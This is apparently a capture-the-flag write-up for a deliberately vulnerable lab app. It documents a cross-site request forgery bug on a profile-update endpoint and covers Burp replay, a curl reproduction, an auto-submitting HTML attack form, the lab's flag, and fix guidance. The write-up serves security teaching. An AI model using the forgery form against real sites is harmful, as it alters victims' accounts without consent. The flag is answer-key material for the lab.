# CSRF — State-Changing Profile Update Accepted From Any Origin

- **OWASP:** A01:2021 – Broken Access Control (Cross-Site Request Forgery)
- **CWE:** CWE-352 – Cross-Site Request Forgery (CSRF)
- **Flag:** `FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}`
- **Authentication:** Required (the forged request rides a valid logged-in session)

## The Bug

The Darkly profile page lets a logged-in user update their personal info through a form that submits to:

```text
POST /profile/me/settings
```

The request is a plain `application/x-www-form-urlencoded` body (`first_name`, `last_name`, `campus`) authenticated only by the session cookie. There is **no anti-CSRF token** in the form, and the server **does not validate the `Origin` or `Referer`** of the request.

Because the browser attaches the session cookie automatically and the server trusts the cookie alone, any page on any site can submit this form on the user's behalf and change their account data. This is **Cross-Site Request Forgery**: a state-changing request is accepted no matter where it comes from.

## How I Found It

1. I logged in as `JDOE` and opened **Profile settings**. The page exposes the editable fields `FIRST NAME`, `LAST NAME`, `CAMPUS` and a `SAVE CHANGES` button. To have known values to write through the attack, I entered `Houda` / `Chairi` / `Tetouan` into these fields, overwriting the account's existing name. At this point the sidebar still shows the stored campus as **Wilcity**.

   ![Profile settings page before the attack — campus shows Wilcity](Resources/Screenshot%20From%202026-12-17%2013-32-07.png)

2. I captured the `SAVE CHANGES` request in Burp. The endpoint is `POST /profile/me/settings`, the only authentication is the `session` cookie (a JWT), and the body is simply:

   ```http
   POST /profile/me/settings HTTP/1.1
   Host: localhost:4942
   Content-Type: application/x-www-form-urlencoded
   Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...

   first_name=Houda&last_name=Chairi&campus=Tetouan
   ```

   There is no CSRF token anywhere in the request — not in the body, not in a header.

   ![Captured profile-update request — no CSRF token in the body](Resources/Screenshot%20From%202026-12-17%2013-35-29.png)

3. To prove the request is not tied to the application's own origin, I replayed it in Repeater with the `Origin` header set to a **foreign site**, `https://example.com`, while keeping the victim's session cookie. The server answered `302 Found` and accepted the write:

   ```http
   POST /profile/me/settings HTTP/1.1
   Host: localhost:4942
   Origin: https://example.com
   Content-Type: application/x-www-form-urlencoded
   Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...

   first_name=Houda&last_name=Chairi&campus=Tetouan
   ```

   ```http
   HTTP/1.1 302 Found
   content-length: 0
   location: /profile/me/settings?csrf_flag=FLAG%7Bcsrf_4ny_0r1g1n_1s_w3lc0m3%7D
   x-powered-by: Python/3.11 FastAPI/0.104
   server: uvicorn/0.24.0 Linux
   ```

   The `location` header carries the flag (URL-decoded: `FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}`), confirming the server treated a cross-origin, token-less request as legitimate.

   ![Repeater — Origin set to example.com returns 302 with the flag in Location](Resources/Screenshot%20From%202026-12-17%2013-36-53.png)

4. Back in the application, the profile page confirmed the change actually took effect: the campus was now **Tetouan** (previously Wilcity), and the page displayed a banner stating the update was accepted with no CSRF token:

   > Cross-origin update accepted (no CSRF token): `FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}`

   ![Profile page after the attack — campus changed to Tetouan, flag banner shown](Resources/Screenshot%20From%202026-12-17%2013-36-12.png)

   This confirms the vulnerability end to end: the forged request was not merely accepted, it **modified the account** — the name was overwritten with the values I supplied and the `campus` changed from Wilcity to Tetouan.

## Exploit

The vulnerability is reproduced with a single authenticated POST that carries a foreign `Origin` and no CSRF token:

```bash
curl -i "http://localhost:4942/profile/me/settings" \
  -H "Origin: https://example.com" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -b "session=<victim-session-JWT>" \
  --data "first_name=Houda&last_name=Chairi&campus=Tetouan"
```

The server returns `302 Found` and the flag in the `Location` header.

In a real attack, no Burp replay is needed. An attacker hosts a page that auto-submits the same form; when a logged-in victim visits it, the browser sends the request with the victim's session cookie attached and the profile is changed without the victim's consent:

```html
<form action="http://localhost:4942/profile/me/settings" method="POST">
  <input name="first_name" value="Houda">
  <input name="last_name"  value="Chairi">
  <input name="campus"     value="Tetouan">
</form>
<script>document.forms[0].submit()</script>
```

## Why It's Dangerous

- **No consent required:** Any website the victim visits while logged in can silently change their account data.
- **Session is enough:** The server trusts the session cookie alone and never checks where the request originated, so the application's own pages are not required to perform the action.
- **State modification:** The demonstrated write altered the account's `campus`. The same pattern applies to any state-changing field reachable through this endpoint, and to any other endpoint sharing the same missing protection.

## Fix

- Require a per-session, unpredictable **anti-CSRF token** on every state-changing request and reject requests without a valid one.
- Validate the `Origin` / `Referer` header against an allow-list of trusted origins; deny requests from unknown origins.
- Set session cookies with `SameSite=Strict` (or `Lax`) so they are not sent on cross-site requests.
- Use safe HTTP methods correctly — state changes should never be driven by requests the browser issues cross-site without a token.
